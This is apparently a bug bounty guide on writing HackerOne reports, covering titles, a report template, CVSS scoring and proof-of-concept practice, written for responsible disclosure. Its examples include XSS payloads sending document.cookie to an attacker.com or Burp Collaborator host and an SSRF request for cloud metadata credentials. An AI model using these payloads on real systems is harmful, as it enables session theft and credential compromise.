# Reporting — HackerOne Report Writing & Communication

How to write reports that get triaged quickly, scored accurately, and paid fairly.

---

## Report Quality Principles

1. **Write for the triager**: They process hundreds of reports. Make yours easy to validate.
2. **Be specific**: Exact URLs, exact payloads, exact steps. No ambiguity.
3. **Show, don't tell**: HTTP requests as text, screenshots as evidence, video for complex chains.
4. **Honest severity**: Inflated CVSS damages your Signal score and credibility.
5. **Business impact**: Explain WHY it matters, not just WHAT it is.

---

## Title Formula

```
[Vulnerability Type] in [Asset/Endpoint] allows [Impact] via [Vector]
```

### Good titles
- `Stored XSS in /profile/bio allows session hijacking via unsanitized markdown`
- `IDOR in /api/v2/invoices/{id} allows access to any user's financial data`
- `SSRF via webhook_url parameter in /integrations/slack allows internal network scanning`
- `SQL Injection in /search allows database extraction via order_by parameter`
- `Authentication bypass in /admin/login via manipulated JWT kid parameter`

### Bad titles
- `XSS found` — Too vague
- `Critical vulnerability in target.com` — No information
- `Multiple issues` — One report per vulnerability

---

## Report Body Template

```markdown
## Summary
[1-2 sentences describing the vulnerability and its location]

## Vulnerability Details
- **Type**: [CWE-XXX: Name]
- **URL/Asset**: [Exact URL or asset identifier]
- **Parameter**: [Affected parameter name]
- **Severity**: [Critical/High/Medium/Low] (CVSS: X.X)

## Steps to Reproduce
1. Navigate to https://target.com/endpoint
2. Log in with credentials (or create a new account)
3. Intercept the request with Burp Suite
4. Modify parameter `id` from `101` to `102`
5. Forward the request
6. Observe: response contains data belonging to user 102

## HTTP Request
POST /api/v2/users/profile HTTP/1.1
Host: target.com
Authorization: Bearer eyJ...
Content-Type: application/json

{"bio": "<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>"}

## HTTP Response
HTTP/1.1 200 OK
Content-Type: application/json

{"status": "success", "message": "Profile updated"}

## Impact
An attacker can [specific action] which allows them to [consequence].
This affects [scope of affected users/data].

Worst case scenario:
- [Impact point 1]
- [Impact point 2]
- [Impact point 3]

## Suggested Remediation
- [Specific fix recommendation 1]
- [Specific fix recommendation 2]

## Supporting Material
- [screenshot1.png] — Description of what it shows
- [video_poc.mp4] — Full exploitation walkthrough
```

---

## CVSS Scoring Guide

### CVSS 3.1 Metrics

| Metric | Values | Common Bug Bounty Scenarios |
|---|---|---|
| **Attack Vector (AV)** | Network / Adjacent / Local / Physical | Most web vulns = Network |
| **Attack Complexity (AC)** | Low / High | Direct exploitation = Low |
| **Privileges Required (PR)** | None / Low / High | Unauthenticated = None |
| **User Interaction (UI)** | None / Required | Reflected XSS = Required |
| **Scope (S)** | Unchanged / Changed | XSS (browser scope change) = Changed |
| **Confidentiality (C)** | None / Low / High | Full data access = High |
| **Integrity (I)** | None / Low / High | Data modification = High |
| **Availability (A)** | None / Low / High | DoS impact = High |

### Common Vulnerability CVSS Scores

| Vulnerability | Typical CVSS | Key Factors |
|---|---|---|
| Stored XSS (admin context) | 8.0-9.0 | AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N |
| Reflected XSS | 5.0-6.5 | Requires user interaction |
| IDOR (read) | 6.0-7.5 | PR:L, C:H, I:N |
| IDOR (write/delete) | 7.0-8.5 | PR:L, C:H, I:H |
| SSRF (internal read) | 7.0-9.0 | Depends on what's accessible |
| SSRF (cloud metadata) | 9.0-10.0 | Full credential compromise |
| SQLi (data extraction) | 8.0-9.5 | C:H, I:H potentially |
| RCE | 9.0-10.0 | Almost always critical |
| Auth bypass | 8.0-9.5 | Full account compromise |
| Open redirect | 3.0-4.5 | Low impact alone |
| Information disclosure | 3.0-6.0 | Depends on data sensitivity |

### Scoring Honestly

- **Don't inflate**: Triagers will adjust down and it hurts your Signal
- **Consider real attack complexity**: Not theoretical best-case
- **Account for actual privileges needed**: Be precise
- **When in doubt, score conservatively**: Better to be upgraded than downgraded

---

## Proof of Concept Best Practices

### Text-based PoC (Required)
```bash
# Always include a curl command triagers can directly execute
curl -X POST https://target.com/api/users/102/documents \
  -H "Authorization: Bearer TOKEN_OF_USER_101" \
  -H "Content-Type: application/json"
```

### Screenshots
- Number them sequentially (step1.png, step2.png, ...)
- Annotate with arrows/boxes highlighting the relevant part
- Include browser URL bar in web screenshots
- Include Burp request/response panels

### Video PoC
- Upload directly to HackerOne (never link external hosts)
- Keep under 3 minutes
- Narrate or add text overlays for clarity
- Show the complete chain from start to exploitation

### XSS PoC
```javascript
// Use document.domain, not alert(1)
<script>alert(document.domain)</script>

// For stored XSS, show cookie access
<script>fetch('https://your-collaborator.burpcollaborator.net/?c='+document.cookie)</script>

// For CSP bypass, demonstrate the bypass method
<script src="https://allowed-cdn.com/angular.js"></script>
```

### SSRF PoC
```bash
# Demonstrate internal access, not just DNS resolution
curl -X POST https://target.com/api/webhook \
  -d '{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'
```

---

## Communication with Triage Teams

### Dos
- Respond to "Needs More Info" within 48 hours
- Provide additional evidence when requested
- Be professional and concise
- Thank the team when resolved
- Request mutual disclosure after resolution

### Don'ts
- Don't ask for status updates repeatedly
- Don't argue severity aggressively
- Don't share report details outside HackerOne
- Don't test further after reporting (unless asked for retest)
- Don't submit multiple reports for the same root cause

### Handling Disagreements

If you disagree with severity assessment:
1. Wait 24 hours before responding (cool down)
2. Present your case with CVSS justification
3. Reference similar disclosed reports with higher severity
4. Explain the business impact in concrete terms
5. Accept the final decision gracefully

### Handling Duplicates

- Duplicates give +2 reputation (if original resolves)
- Don't argue about duplicates unless you have clear evidence of priority
- Focus on finding unique bugs rather than disputing duplicates
- Check Hacktivity before reporting common findings

---

## Post-Resolution

1. **Request disclosure**: Builds your public profile on Hacktivity
2. **Collect bounty**: Verify payment method (PayPal, bank, crypto)
3. **Track for taxes**: Bounty income is taxable
4. **Learn from the fix**: Understand how they patched it
5. **Retest**: Check if the fix is complete (might find bypass)
